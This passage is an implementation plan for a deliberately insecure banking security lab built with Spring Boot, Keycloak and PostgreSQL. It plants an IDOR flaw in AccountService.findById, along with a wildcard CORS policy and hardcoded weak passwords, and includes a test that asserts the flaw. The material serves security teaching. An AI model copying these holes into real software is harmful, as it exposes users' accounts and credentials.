# Topics 01–02: Base App and Broken Access Control — Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build a minimal Angular + Spring Boot + Keycloak + PostgreSQL banking app in Docker (topic 01), then prove and fix an IDOR/broken-access-control flaw in it with automated tests (topic 02).

**Architecture:** Four Docker services on one compose network. Keycloak issues JWTs; Spring Boot is a pure OAuth2 resource server that validates them and owns the banking data in PostgreSQL; Angular is a public OIDC client that attaches the bearer token. Topic 01 ships the app deliberately unhardened. Topic 02 adds a separate REST-assured test module that first proves the flaw is exploitable (tag `02-vuln`), then flips its assertions when the ownership check lands (tag `02-fixed`).

**Tech Stack:** Java 21 / Spring Boot 3.4, PostgreSQL 16, Keycloak 26, Angular 19 + keycloak-js 26, Docker Compose, JUnit 5 + REST-assured.

## Global Constraints

- **Host Java is 1.8.0_202 — too old for Spring Boot 3.** All Maven work runs inside a container via `scripts/mvn.ps1`. Never run bare `mvn` for this project. (Optional: installing JDK 21 locally lets you call `mvn` directly, but every command in this plan is written for the wrapper.)
- **Shell is Windows PowerShell.** Commands use PowerShell syntax; `${PWD}` and backtick line-continuation, never `\`.
- Ports: Keycloak `8080`, backend `8081`, frontend `4200`, PostgreSQL `5432`. Do not change them — realm redirect URIs and CORS config depend on them.
- Fixed identities, seeded from version control: `alice` (customer, owns account `1001`), `bob` (customer, owns account `2002`), `admin` (admin role). Password for all three: `password`.
- Database `bankdb`, user `bank`, password `bankpass`. Keycloak admin `admin` / `admin`. These are deliberately weak and hardcoded — they are the planted flaw for topic 06.
- Realm name is `bank`; public client id is `bank-frontend`.
- The JPA entity for transactions maps to table `bank_transaction`. `transaction` is a reserved word in PostgreSQL.
- Branching: `01-base-app` branches from `main`; `02-broken-access-control` branches from `main` after topic 01 merges. Tags `02-vuln` and `02-fixed` are mandatory.
- Every commit message uses Conventional Commits (`feat:`, `fix:`, `docs:`, `test:`, `chore:`).

## File Structure

| Path | Responsibility |
|---|---|
| `docker-compose.yml` | the four services and their wiring |
| `scripts/mvn.ps1` | run Maven in a JDK 21 container against a given module |
| `scripts/smoke.ps1` | prove the stack is up before debugging anything else |
| `keycloak/realm.json` | realm, client, roles, users — as code |
| `backend/pom.xml` | backend dependencies |
| `backend/src/main/resources/application.yml` | datasource, JPA, JWT validation |
| `backend/src/main/resources/data.sql` | seed customers and accounts |
| `backend/.../config/SecurityConfig.java` | resource-server + CORS setup |
| `backend/.../domain/` | `Customer`, `Account`, `BankTransaction` entities |
| `backend/.../repository/` | Spring Data repositories |
| `backend/.../service/AccountService.java` | account lookup — where the ownership check lands in topic 02 |
| `backend/.../service/TransferService.java` | transfer execution — second ownership check |
| `backend/.../web/` | one controller per resource, plus DTOs |
| `frontend/src/app/auth/keycloak.ts` | Keycloak instance + init |
| `frontend/src/app/auth/token.interceptor.ts` | attaches the bearer token |
| `frontend/src/app/accounts/` | account list screen |
| `frontend/src/app/transfer/` | transfer form screen |
| `security-tests/` | standalone Maven module, REST-assured attack tests |
| `docs/topics/`, `docs/exploits/`, `docs/compliance/` | the lesson, the PoC, the matrices |

---

## Task 1: Repository scaffolding and the Maven wrapper

**Files:**
- Create: `.gitignore`, `README.md`, `scripts/mvn.ps1`, `docs/topics/.gitkeep`, `docs/exploits/.gitkeep`, `docs/compliance/.gitkeep`

**Interfaces:**
- Consumes: nothing.
- Produces: `.\scripts\mvn.ps1 <module> <maven-args...>` — runs Maven 3.9 on JDK 21 in a throwaway container, bind-mounting `<module>` as `/app` and the host `~/.m2` cache. Every later task uses this to build and test Java code.

- [ ] **Step 1: Create the topic branch**

```powershell
git checkout -b 01-base-app
```

- [ ] **Step 2: Write `.gitignore`**

```gitignore
# Java
target/
*.class

# Node / Angular
node_modules/
dist/
.angular/

# IDE
.idea/
*.iml
.vscode/

# OS
Thumbs.db
.DS_Store

# Local env overrides
.env
```

- [ ] **Step 3: Write `scripts/mvn.ps1`**

```powershell
<#
.SYNOPSIS
  Runs Maven inside a JDK 21 container.
.DESCRIPTION
  The host JDK is Java 8, which cannot build Spring Boot 3. This wrapper runs
  Maven 3.9 on Eclipse Temurin 21 in a throwaway container, mounting the module
  as /app and reusing the host ~/.m2 cache so dependencies download only once.
.EXAMPLE
  .\scripts\mvn.ps1 backend clean package
  .\scripts\mvn.ps1 security-tests test
#>
param(
  [Parameter(Mandatory = $true)]
  [string]$Module,

  [Parameter(Mandatory = $true, ValueFromRemainingArguments = $true)]
  [string[]]$MavenArgs
)

$ErrorActionPreference = 'Stop'

$modulePath = Join-Path $PSScriptRoot "..\$Module" | Resolve-Path
$m2Path = Join-Path $HOME ".m2"
if (-not (Test-Path $m2Path)) { New-Item -ItemType Directory $m2Path | Out-Null }

# host.docker.internal lets tests running in this container reach services
# published on the host by docker-compose.
docker run --rm `
  -v "${modulePath}:/app" `
  -v "${m2Path}:/root/.m2" `
  -w /app `
  -e BANK_BASE_URL=http://host.docker.internal:8081 `
  -e KEYCLOAK_BASE_URL=http://host.docker.internal:8080 `
  --add-host host.docker.internal:host-gateway `
  maven:3.9-eclipse-temurin-21 mvn @MavenArgs

if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }
```

- [ ] **Step 4: Verify the wrapper reaches a working JDK 21**

```powershell
New-Item -ItemType Directory -Force docs\topics, docs\exploits, docs\compliance, scripts | Out-Null
docker run --rm maven:3.9-eclipse-temurin-21 java -version
```

Expected: output containing `openjdk version "21`. If Docker pulls the image first, that is normal and takes a minute.

- [ ] **Step 5: Write `README.md`**

```markdown
# apps-sec-poc — Banking Application Security Lab

A deliberately vulnerable mini-bank (Angular + Spring Boot + Keycloak + PostgreSQL,
all in Docker) used to learn application security hands-on, and to produce
compliance evidence against OWASP Top 10, OWASP ASVS Level 1, and ISO 27001
Annex A.

> **This code is intentionally insecure.** It exists to be attacked. Never deploy
> any part of it, and never run the attacks in this repository against a system
> you do not own.

## Design

See [`docs/superpowers/specs/2026-07-22-banking-app-security-lab-design.md`](docs/superpowers/specs/2026-07-22-banking-app-security-lab-design.md).

## How this repository is organised

Each topic is a branch in a cumulative chain: every branch starts from the
previous one, so the application grows and progressively hardens. Each topic
carries two tags — `NN-vuln` (the flaw, plus a test proving it is exploitable)
and `NN-fixed` (the patch, plus the same test asserting the attack now fails).
The `git diff` between the two tags is the lesson.

## Topics

| # | Branch | Vulnerability class | OWASP Top 10 | Status |
|---|---|---|---|---|
| 01 | `01-base-app` | *(scaffolding — no lesson)* | — | in progress |
| 02 | `02-broken-access-control` | IDOR on accounts and transfers | A01 | planned |
| 03 | `03-auth-jwt-flaws` | unvalidated JWT issuer / audience / expiry | A07 | planned |
| 04 | `04-injection-xss` | stored XSS, SQL injection | A03 | planned |
| 05 | `05-business-logic` | negative amounts, transfer race condition | A04 | planned |
| 06 | `06-secrets-and-config` | hardcoded secrets, verbose errors, CORS `*` | A05 | planned |
| 07 | `07-vulnerable-dependencies` | known-CVE dependency | A06 | planned |
| 08 | `08-logging-and-audit` | no audit trail | A09 | planned |
| 09 | `09-compliance-audit` | *(report only)* | — | planned |

## Compliance evidence

- [OWASP Top 10 map](docs/compliance/owasp-top10.md)
- [OWASP ASVS Level 1 checklist](docs/compliance/asvs-checklist.md)
- [ISO 27001 Annex A mapping](docs/compliance/iso27001-mapping.md)

## Prerequisites

- Docker Desktop
- Node.js 20+ and npm
- No local JDK required — Maven runs in a container via `scripts/mvn.ps1`

## Running

```powershell
docker compose up -d --build
.\scripts\smoke.ps1
```

Then open http://localhost:4200 and log in as `alice` / `password`.
```

- [ ] **Step 6: Commit**

```powershell
git add .gitignore README.md scripts docs
git commit -m "chore: scaffold repository and containerised Maven wrapper"
```

---

## Task 2: PostgreSQL service and seed data

**Files:**
- Create: `docker-compose.yml`, `backend/src/main/resources/data.sql`

**Interfaces:**
- Consumes: nothing.
- Produces: a `postgres` service on `localhost:5432`, database `bankdb`, user `bank`, password `bankpass`, on compose network alias `postgres`. `data.sql` seeds customers `1,2,3` and accounts `1001,2002`; the backend loads it in Task 5.

- [ ] **Step 1: Write `docker-compose.yml` with the database only**

```yaml
services:
  postgres:
    image: postgres:16-alpine
    container_name: bank-postgres
    environment:
      POSTGRES_DB: bankdb
      POSTGRES_USER: bank
      POSTGRES_PASSWORD: bankpass
    ports:
      - "5432:5432"
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U bank -d bankdb"]
      interval: 5s
      timeout: 5s
      retries: 10
```

- [ ] **Step 2: Start it and verify it is healthy**

```powershell
docker compose up -d postgres
docker compose ps
```

Expected: `bank-postgres` with state `running` and `(healthy)`. If it says `starting`, wait ten seconds and re-run — the healthcheck needs a moment.

- [ ] **Step 3: Verify you can query it**

```powershell
docker compose exec postgres psql -U bank -d bankdb -c "SELECT version();"
```

Expected: a single row containing `PostgreSQL 16`.

- [ ] **Step 4: Write `backend/src/main/resources/data.sql`**

Customers and accounts get explicit primary keys because the application never
creates them — they are fixed lab identities. Only transactions are generated at
runtime, so only they need an identity column.

```sql
-- Lab identities. alice attacks, bob is the victim, admin is the escalation target.
INSERT INTO customer (id, username, full_name) VALUES
  (1, 'alice', 'Alice Martin'),
  (2, 'bob',   'Bob Durand'),
  (3, 'admin', 'Admin User');

INSERT INTO account (id, iban, balance, owner_id) VALUES
  (1001, 'FR7630001007941234567890185', 5000.00, 1),
  (2002, 'FR7630004000031234567890143', 3000.00, 2);
```

- [ ] **Step 5: Commit**

```powershell
git add docker-compose.yml backend/src/main/resources/data.sql
git commit -m "feat: add postgres service and lab seed data"
```

---

## Task 3: Keycloak realm as code

**Files:**
- Create: `keycloak/realm.json`
- Modify: `docker-compose.yml` (add the `keycloak` service)

**Interfaces:**
- Consumes: nothing.
- Produces: realm `bank` at `http://localhost:8080/realms/bank`. Public client `bank-frontend` with PKCE and direct-access grants enabled. Realm roles `customer` and `admin`. Users `alice`, `bob`, `admin`, all with password `password`. Tasks 4 and 11 obtain tokens from `POST /realms/bank/protocol/openid-connect/token`.

- [ ] **Step 1: Write `keycloak/realm.json`**

`directAccessGrantsEnabled` is on so that `curl` and the REST-assured tests can
fetch a token with a username and password instead of driving a browser.

```json
{
  "realm": "bank",
  "enabled": true,
  "sslRequired": "none",
  "registrationAllowed": false,
  "accessTokenLifespan": 900,
  "roles": {
    "realm": [
      { "name": "customer", "description": "Retail banking customer" },
      { "name": "admin", "description": "Back-office administrator" }
    ]
  },
  "clients": [
    {
      "clientId": "bank-frontend",
      "name": "Bank Frontend (Angular)",
      "enabled": true,
      "publicClient": true,
      "standardFlowEnabled": true,
      "directAccessGrantsEnabled": true,
      "serviceAccountsEnabled": false,
      "redirectUris": ["http://localhost:4200/*"],
      "webOrigins": ["http://localhost:4200"],
      "attributes": {
        "pkce.code.challenge.method": "S256"
      }
    }
  ],
  "users": [
    {
      "username": "alice",
      "enabled": true,
      "emailVerified": true,
      "firstName": "Alice",
      "lastName": "Martin",
      "email": "alice@bank.local",
      "credentials": [{ "type": "password", "value": "password", "temporary": false }],
      "realmRoles": ["customer"]
    },
    {
      "username": "bob",
      "enabled": true,
      "emailVerified": true,
      "firstName": "Bob",
      "lastName": "Durand",
      "email": "bob@bank.local",
      "credentials": [{ "type": "password", "value": "password", "temporary": false }],
      "realmRoles": ["customer"]
    },
    {
      "username": "admin",
      "enabled": true,
      "emailVerified": true,
      "firstName": "Admin",
      "lastName": "User",
      "email": "admin@bank.local",
      "credentials": [{ "type": "password", "value": "password", "temporary": false }],
      "realmRoles": ["admin"]
    }
  ]
}
```

- [ ] **Step 2: Add the Keycloak service to `docker-compose.yml`**

Insert this after the `postgres` service, at the same indentation level:

```yaml
  keycloak:
    image: quay.io/keycloak/keycloak:26.0
    container_name: bank-keycloak
    command: ["start-dev", "--import-realm"]
    environment:
      KC_BOOTSTRAP_ADMIN_USERNAME: admin
      KC_BOOTSTRAP_ADMIN_PASSWORD: admin
      KC_HEALTH_ENABLED: "true"
    volumes:
      - ./keycloak:/opt/keycloak/data/import:ro
    ports:
      - "8080:8080"
      - "9000:9000"
    healthcheck:
      test: ["CMD-SHELL", "exec 3<>/dev/tcp/127.0.0.1/9000 && echo -e 'GET /health/ready HTTP/1.1\\r\\nHost: localhost\\r\\nConnection: close\\r\\n\\r\\n' >&3 && cat <&3 | grep -q '\"status\": \"UP\"'"]
      interval: 10s
      timeout: 5s
      retries: 20
      start_period: 30s
```

- [ ] **Step 3: Start Keycloak and wait for the realm import**

```powershell
docker compose up -d keycloak
docker compose logs -f keycloak
```

Expected: a line containing `Imported realm bank from file`, then `Keycloak 26.0 ... started`. Press `Ctrl+C` to stop following the logs. First start takes 30–60 seconds.

- [ ] **Step 4: Verify the realm is published**

```powershell
(Invoke-RestMethod http://localhost:8080/realms/bank/.well-known/openid-configuration).issuer
```

Expected: `http://localhost:8080/realms/bank`

- [ ] **Step 5: Verify alice can get a token**

```powershell
$body = @{
  client_id  = 'bank-frontend'
  grant_type = 'password'
  username   = 'alice'
  password   = 'password'
}
$token = (Invoke-RestMethod -Method Post `
  -Uri http://localhost:8080/realms/bank/protocol/openid-connect/token `
  -Body $body).access_token
$token.Substring(0, 40)
```

Expected: the first 40 characters of a JWT, beginning `eyJ`. Paste the full `$token` into https://jwt.io to see the `preferred_username` claim — that claim is how the backend will identify the caller.

- [ ] **Step 6: Commit**

```powershell
git add keycloak/realm.json docker-compose.yml
git commit -m "feat: add keycloak service with bank realm as code"
```

---

## Task 4: Spring Boot resource server with `GET /api/me`

**Files:**
- Create: `backend/pom.xml`, `backend/Dockerfile`, `backend/src/main/resources/application.yml`, `backend/src/main/java/local/bank/BankApplication.java`, `backend/src/main/java/local/bank/config/SecurityConfig.java`, `backend/src/main/java/local/bank/web/MeController.java`
- Test: `backend/src/test/java/local/bank/web/MeControllerTest.java`
- Modify: `docker-compose.yml` (add the `backend` service)

**Interfaces:**
- Consumes: the Keycloak realm from Task 3.
- Produces: base package `local.bank`. `GET /api/me` returns `{"username": "<preferred_username>"}`. `SecurityConfig` requires a valid JWT on every `/api/**` route and permits `/actuator/health`. Later tasks read the caller's username with `jwt.getClaimAsString("preferred_username")`.

- [ ] **Step 1: Write `backend/pom.xml`**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 https://maven.apache.org/xsd/maven-4.0.0.xsd">
  <modelVersion>4.0.0</modelVersion>

  <parent>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-parent</artifactId>
    <version>3.4.1</version>
    <relativePath/>
  </parent>

  <groupId>local.bank</groupId>
  <artifactId>bank-backend</artifactId>
  <version>0.1.0</version>
  <name>bank-backend</name>

  <properties>
    <java.version>21</java.version>
  </properties>

  <dependencies>
    <dependency>
      <groupId>org.springframework.boot</groupId>
      <artifactId>spring-boot-starter-web</artifactId>
    </dependency>
    <dependency>
      <groupId>org.springframework.boot</groupId>
      <artifactId>spring-boot-starter-data-jpa</artifactId>
    </dependency>
    <dependency>
      <groupId>org.springframework.boot</groupId>
      <artifactId>spring-boot-starter-oauth2-resource-server</artifactId>
    </dependency>
    <dependency>
      <groupId>org.springframework.boot</groupId>
      <artifactId>spring-boot-starter-validation</artifactId>
    </dependency>
    <dependency>
      <groupId>org.springframework.boot</groupId>
      <artifactId>spring-boot-starter-actuator</artifactId>
    </dependency>
    <dependency>
      <groupId>org.postgresql</groupId>
      <artifactId>postgresql</artifactId>
      <scope>runtime</scope>
    </dependency>

    <dependency>
      <groupId>org.springframework.boot</groupId>
      <artifactId>spring-boot-starter-test</artifactId>
      <scope>test</scope>
    </dependency>
    <dependency>
      <groupId>org.springframework.security</groupId>
      <artifactId>spring-security-test</artifactId>
      <scope>test</scope>
    </dependency>
    <dependency>
      <groupId>com.h2database</groupId>
      <artifactId>h2</artifactId>
      <scope>test</scope>
    </dependency>
  </dependencies>

  <build>
    <plugins>
      <plugin>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-maven-plugin</artifactId>
      </plugin>
    </plugins>
  </build>
</project>
```

- [ ] **Step 2: Write `backend/src/main/java/local/bank/BankApplication.java`**

```java
package local.bank;

import org.springframework.boot.SpringApplication;
import org.springframework.boot.autoconfigure.SpringBootApplication;

@SpringBootApplication
public class BankApplication {
    public static void main(String[] args) {
        SpringApplication.run(BankApplication.class, args);
    }
}
```

- [ ] **Step 3: Write the failing test `backend/src/test/java/local/bank/web/MeControllerTest.java`**

```java
package local.bank.web;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.web.servlet.MockMvc;

import static org.springframework.security.test.web.servlet.request.SecurityMockMvcRequestPostProcessors.jwt;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("test")
class MeControllerTest {

    @Autowired
    MockMvc mockMvc;

    @Test
    void returnsUsernameFromTokenClaim() throws Exception {
        mockMvc.perform(get("/api/me")
                        .with(jwt().jwt(j -> j.claim("preferred_username", "alice"))))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.username").value("alice"));
    }

    @Test
    void rejectsRequestWithoutToken() throws Exception {
        mockMvc.perform(get("/api/me"))
                .andExpect(status().isUnauthorized());
    }
}
```

- [ ] **Step 4: Write the test profile `backend/src/test/resources/application-test.yml`**

Tests must not need Docker, Keycloak, or PostgreSQL. This profile swaps in H2 and
a dummy issuer; `@WithMockJwt`-style test tokens never hit a real JWKS endpoint.

```yaml
spring:
  datasource:
    url: jdbc:h2:mem:banktest;DB_CLOSE_DELAY=-1;MODE=PostgreSQL
    driver-class-name: org.h2.Driver
    username: sa
    password: ""
  jpa:
    hibernate:
      ddl-auto: create-drop
    defer-datasource-initialization: true
  sql:
    init:
      mode: always
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: http://localhost:8080/realms/bank
          jwk-set-uri: http://localhost:8080/realms/bank/protocol/openid-connect/certs
```

- [ ] **Step 5: Write `backend/src/main/resources/application.yml`**

Note the two separate JWT URIs. Inside the compose network the backend reaches
Keycloak as `keycloak:8080`, but the token the browser holds carries
`iss: http://localhost:8080/realms/bank`. `jwk-set-uri` says where to fetch the
signing keys; `issuer-uri` says what the `iss` claim must equal. Setting only one
of them is the single most common cause of a mysterious 401 in this stack.

```yaml
server:
  port: 8081

spring:
  datasource:
    url: jdbc:postgresql://postgres:5432/bankdb
    username: bank
    password: bankpass
  jpa:
    hibernate:
      ddl-auto: create-drop
    defer-datasource-initialization: true
    open-in-view: false
  sql:
    init:
      mode: always
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: http://localhost:8080/realms/bank
          jwk-set-uri: http://keycloak:8080/realms/bank/protocol/openid-connect/certs

management:
  endpoints:
    web:
      exposure:
        include: health
```

- [ ] **Step 6: Write `backend/src/main/java/local/bank/config/SecurityConfig.java`**

The wildcard CORS policy below is deliberate: it is the planted flaw for topic 06.

```java
package local.bank.config;

import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.config.annotation.web.configurers.AbstractHttpConfigurer;
import org.springframework.security.web.SecurityFilterChain;
import org.springframework.web.cors.CorsConfiguration;
import org.springframework.web.cors.CorsConfigurationSource;
import org.springframework.web.cors.UrlBasedCorsConfigurationSource;

import java.util.List;

@Configuration
public class SecurityConfig {

    @Bean
    SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .csrf(AbstractHttpConfigurer::disable)
            .cors(cors -> cors.configurationSource(corsConfigurationSource()))
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/actuator/health").permitAll()
                .anyRequest().authenticated())
            .oauth2ResourceServer(oauth2 -> oauth2.jwt(jwt -> {}));
        return http.build();
    }

    // TOPIC 06 (A05 Security Misconfiguration): deliberately permissive.
    @Bean
    CorsConfigurationSource corsConfigurationSource() {
        CorsConfiguration config = new CorsConfiguration();
        config.setAllowedOriginPatterns(List.of("*"));
        config.setAllowedMethods(List.of("GET", "POST", "PUT", "DELETE", "OPTIONS"));
        config.setAllowedHeaders(List.of("*"));
        UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration("/**", config);
        return source;
    }
}
```

- [ ] **Step 7: Write `backend/src/main/java/local/bank/web/MeController.java`**

```java
package local.bank.web;

import org.springframework.security.core.annotation.AuthenticationPrincipal;
import org.springframework.security.oauth2.jwt.Jwt;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;

import java.util.Map;

@RestController
@RequestMapping("/api")
public class MeController {

    @GetMapping("/me")
    public Map<String, String> me(@AuthenticationPrincipal Jwt jwt) {
        return Map.of("username", jwt.getClaimAsString("preferred_username"));
    }
}
```

- [ ] **Step 8: Run the tests**

```powershell
.\scripts\mvn.ps1 backend test
```

Expected: `Tests run: 2, Failures: 0, Errors: 0` and `BUILD SUCCESS`. The first run downloads dependencies and takes several minutes; later runs are fast because `~/.m2` is cached.

- [ ] **Step 9: Write `backend/Dockerfile`**

```dockerfile
# Build stage — compiles with JDK 21 so the host JDK version is irrelevant.
FROM maven:3.9-eclipse-temurin-21 AS build
WORKDIR /app
COPY pom.xml .
RUN mvn -B dependency:go-offline
COPY src ./src
RUN mvn -B -DskipTests package

# Runtime stage
FROM eclipse-temurin:21-jre-alpine
WORKDIR /app
COPY --from=build /app/target/bank-backend-0.1.0.jar app.jar
EXPOSE 8081
ENTRYPOINT ["java", "-jar", "/app/app.jar"]
```

- [ ] **Step 10: Add the backend service to `docker-compose.yml`**

Insert after the `keycloak` service, at the same indentation level:

```yaml
  backend:
    build: ./backend
    container_name: bank-backend
    depends_on:
      postgres:
        condition: service_healthy
      keycloak:
        condition: service_healthy
    ports:
      - "8081:8081"
    healthcheck:
      test: ["CMD", "wget", "-qO-", "http://localhost:8081/actuator/health"]
      interval: 10s
      timeout: 5s
      retries: 12
      start_period: 20s
```

- [ ] **Step 11: Build and start the backend**

```powershell
docker compose up -d --build backend
docker compose logs backend --tail 30
```

Expected: `Started BankApplication in ... seconds`.

- [ ] **Step 12: Verify `/api/me` end to end**

```powershell
$body = @{ client_id='bank-frontend'; grant_type='password'; username='alice'; password='password' }
$token = (Invoke-RestMethod -Method Post -Uri http://localhost:8080/realms/bank/protocol/openid-connect/token -Body $body).access_token
Invoke-RestMethod http://localhost:8081/api/me -Headers @{ Authorization = "Bearer $token" }
```

Expected: `username : alice`

- [ ] **Step 13: Verify an anonymous call is rejected**

```powershell
try { Invoke-RestMethod http://localhost:8081/api/me } catch { $_.Exception.Response.StatusCode }
```

Expected: `Unauthorized`

- [ ] **Step 14: Commit**

```powershell
git add backend docker-compose.yml
git commit -m "feat: add spring boot resource server with /api/me"
```

---

## Task 5: Accounts — domain, repositories, and the two read endpoints

**Files:**
- Create: `backend/src/main/java/local/bank/domain/Customer.java`, `domain/Account.java`, `domain/BankTransaction.java`, `repository/CustomerRepository.java`, `repository/AccountRepository.java`, `repository/BankTransactionRepository.java`, `service/AccountService.java`, `web/AccountController.java`, `web/dto/AccountDto.java`, `web/dto/AccountDetailDto.java`, `web/dto/TransactionDto.java`
- Test: `backend/src/test/java/local/bank/service/AccountServiceTest.java`

**Interfaces:**
- Consumes: `SecurityConfig` and the `preferred_username` claim from Task 4; `data.sql` from Task 2.
- Produces:
  - `AccountService.findOwnedBy(String username) : List<Account>`
  - `AccountService.findById(Long accountId, String username) : Account` — **no ownership check in topic 01**; the `username` parameter exists but is unused. Task 12 adds the check here.
  - `GET /api/accounts` → `[{ "id", "iban", "balance" }]`
  - `GET /api/accounts/{id}` → `{ "id", "iban", "balance", "ownerUsername", "transactions": [{ "id", "amount", "description", "direction", "createdAt" }] }`
  - `BankTransactionRepository.findByFromAccountIdOrToAccountIdOrderByCreatedAtDesc(Long, Long)`

- [ ] **Step 1: Write `backend/src/main/java/local/bank/domain/Customer.java`**

```java
package local.bank.domain;

import jakarta.persistence.Column;
import jakarta.persistence.Entity;
import jakarta.persistence.Id;

@Entity
public class Customer {

    @Id
    private Long id;

    @Column(nullable = false, unique = true)
    private String username;

    @Column(name = "full_name", nullable = false)
    private String fullName;

    protected Customer() {
    }

    public Long getId() {
        return id;
    }

    public String getUsername() {
        return username;
    }

    public String getFullName() {
        return fullName;
    }
}
```

- [ ] **Step 2: Write `backend/src/main/java/local/bank/domain/Account.java`**

```java
package local.bank.domain;

import jakarta.persistence.Entity;
import jakarta.persistence.FetchType;
import jakarta.persistence.Id;
import jakarta.persistence.JoinColumn;
import jakarta.persistence.ManyToOne;

import java.math.BigDecimal;

@Entity
public class Account {

    @Id
    private Long id;

    private String iban;

    private BigDecimal balance;

    @ManyToOne(fetch = FetchType.EAGER)
    @JoinColumn(name = "owner_id", nullable = false)
    private Customer owner;

    protected Account() {
    }

    public Long getId() {
        return id;
    }

    public String getIban() {
        return iban;
    }

    public BigDecimal getBalance() {
        return balance;
    }

    public void setBalance(BigDecimal balance) {
        this.balance = balance;
    }

    public Customer getOwner() {
        return owner;
    }
}
```

- [ ] **Step 3: Write `backend/src/main/java/local/bank/domain/BankTransaction.java`**

`transaction` is a reserved word in PostgreSQL, hence the explicit table name.

```java
package local.bank.domain;

import jakarta.persistence.Entity;
import jakarta.persistence.GeneratedValue;
import jakarta.persistence.GenerationType;
import jakarta.persistence.Id;
import jakarta.persistence.Table;

import java.math.BigDecimal;
import java.time.Instant;

@Entity
@Table(name = "bank_transaction")
public class BankTransaction {

    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;

    private Long fromAccountId;

    private Long toAccountId;

    private BigDecimal amount;

    private String description;

    private Instant createdAt;

    protected BankTransaction() {
    }

    public BankTransaction(Long fromAccountId, Long toAccountId, BigDecimal amount,
                           String description, Instant createdAt) {
        this.fromAccountId = fromAccountId;
        this.toAccountId = toAccountId;
        this.amount = amount;
        this.description = description;
        this.createdAt = createdAt;
    }

    public Long getId() {
        return id;
    }

    public Long getFromAccountId() {
        return fromAccountId;
    }

    public Long getToAccountId() {
        return toAccountId;
    }

    public BigDecimal getAmount() {
        return amount;
    }

    public String getDescription() {
        return description;
    }

    public Instant getCreatedAt() {
        return createdAt;
    }
}
```

- [ ] **Step 4: Write the three repositories**

`backend/src/main/java/local/bank/repository/CustomerRepository.java`:

```java
package local.bank.repository;

import local.bank.domain.Customer;
import org.springframework.data.jpa.repository.JpaRepository;

import java.util.Optional;

public interface CustomerRepository extends JpaRepository<Customer, Long> {
    Optional<Customer> findByUsername(String username);
}
```

`backend/src/main/java/local/bank/repository/AccountRepository.java`:

```java
package local.bank.repository;

import local.bank.domain.Account;
import org.springframework.data.jpa.repository.JpaRepository;

import java.util.List;

public interface AccountRepository extends JpaRepository<Account, Long> {
    List<Account> findByOwnerUsername(String username);
}
```

`backend/src/main/java/local/bank/repository/BankTransactionRepository.java`:

```java
package local.bank.repository;

import local.bank.domain.BankTransaction;
import org.springframework.data.jpa.repository.JpaRepository;

import java.util.List;

public interface BankTransactionRepository extends JpaRepository<BankTransaction, Long> {
    List<BankTransaction> findByFromAccountIdOrToAccountIdOrderByCreatedAtDesc(Long fromAccountId,
                                                                              Long toAccountId);
}
```

- [ ] **Step 5: Write the failing test `backend/src/test/java/local/bank/service/AccountServiceTest.java`**

Read the second test carefully: it asserts the **flaw**. Topic 01 ships the app
insecure on purpose, so the test locks in the insecure behaviour and makes the
topic 02 fix visible as a deliberate change rather than an accident.

```java
package local.bank.service;

import local.bank.domain.Account;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.context.ActiveProfiles;

import java.util.List;

import static org.assertj.core.api.Assertions.assertThat;

@SpringBootTest
@ActiveProfiles("test")
class AccountServiceTest {

    @Autowired
    AccountService accountService;

    @Test
    void listsOnlyTheAccountsOwnedByTheCaller() {
        List<Account> aliceAccounts = accountService.findOwnedBy("alice");

        assertThat(aliceAccounts).hasSize(1);
        assertThat(aliceAccounts.get(0).getId()).isEqualTo(1001L);
    }

    // TOPIC 01: documents the planted flaw. Topic 02 replaces this test.
    @Test
    void findByIdReturnsAnyAccountRegardlessOfOwner() {
        Account bobsAccount = accountService.findById(2002L, "alice");

        assertThat(bobsAccount.getOwner().getUsername()).isEqualTo("bob");
    }
}
```

- [ ] **Step 6: Run the test to verify it fails**

```powershell
.\scripts\mvn.ps1 backend test -Dtest=AccountServiceTest
```

Expected: `BUILD FAILURE` with a compilation error — `cannot find symbol: class AccountService`.

- [ ] **Step 7: Write `backend/src/main/java/local/bank/service/AccountService.java`**

```java
package local.bank.service;

import local.bank.domain.Account;
import local.bank.repository.AccountRepository;
import org.springframework.stereotype.Service;
import org.springframework.web.server.ResponseStatusException;
import org.springframework.http.HttpStatus;

import java.util.List;

@Service
public class AccountService {

    private final AccountRepository accountRepository;

    public AccountService(AccountRepository accountRepository) {
        this.accountRepository = accountRepository;
    }

    public List<Account> findOwnedBy(String username) {
        return accountRepository.findByOwnerUsername(username);
    }

    /**
     * TOPIC 02 (A01 Broken Access Control): {@code callerUsername} is accepted and
     * then ignored. Any authenticated user can read any account by guessing its id.
     * The ownership check belongs here.
